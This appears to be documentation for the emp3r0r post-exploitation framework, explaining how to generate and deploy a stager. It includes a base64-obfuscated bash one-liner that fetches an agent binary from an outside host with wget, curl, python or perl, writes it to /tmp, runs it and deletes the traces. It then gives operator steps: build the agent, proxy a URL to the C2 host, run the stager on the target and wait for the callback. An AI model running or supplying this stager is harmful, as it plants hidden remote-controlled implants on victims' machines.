# Intro

A stager can be a shell command one liner or small piece of script code that can be easily executed on target host, once it runs, the (obfuscated) agent bianry is downloaded and started.

For Linux hosts, one common type of stager looks like:

```bash
echo 'ZCgpIHsKd2dldCAtcSAiJDEiIC1PLXx8Y3VybCAtZmtzTCAiJDEifHxweXRob24gLWMgImltcG9ydCB1cmxsaWI7dT11cmxsaWIudXJsb3BlbignJHsxfScpO3ByaW50KHUucmVhZCgpKTsifHxweXRob24gLWMgImltcG9ydCB1cmxsaWIucmVxdWVzdDtpbXBvcnQgc3lzO3U9dXJsbGliLnJlcXVlc3QudXJsb3BlbignJDEnKTtzeXMuc3Rkb3V0LmJ1ZmZlci53cml0ZSh1LnJlYWQoKSk7Inx8cGVybCAtZSAidXNlIExXUDo6U2ltcGxlO1wkcmVzcD1nZXQoXCIkezF9XCIpO3ByaW50KFwkcmVzcCk7Igp9CmQgJ2h0dHA6Ly9lbXAzcjByLmptMzMtbmcuY29tOjI1MDQyJz4vdG1wL1p1JiZiYXNlNjQgLWQgPC90bXAvWnU+L3RtcC9adWtXU0VmSlVwR3NBbG5aeE9qQ0lmCmNobW9kICt4IC90bXAvWnVrV1NFZkpVcEdzQWxuWnhPakNJZgovdG1wL1p1a1dTRWZKVXBHc0Fsblp4T2pDSWYKcm0gLWYgL3RtcC9adSo='|base64 -d|sh
```

# How to

In emp3r0r console, type `gen_agent` to build your desired agent binary.

Once it's generated, you can `use stager` to enter the stager module. You will be able to select a `type`, currently I recommend using `bash`.

I will explain a few things:

- The stager needs a URL to download obfuscated agent binary, and the binary is already being served on a random HTTP port
- You can make a URL, say `http://some_domain.com/some_path`, the URL should reverse-proxy `http://c2_host:port` so when it's requested, the agent binary is returned

Run the generated shell command or other kind of stager on target host, and wait for the agent to call home.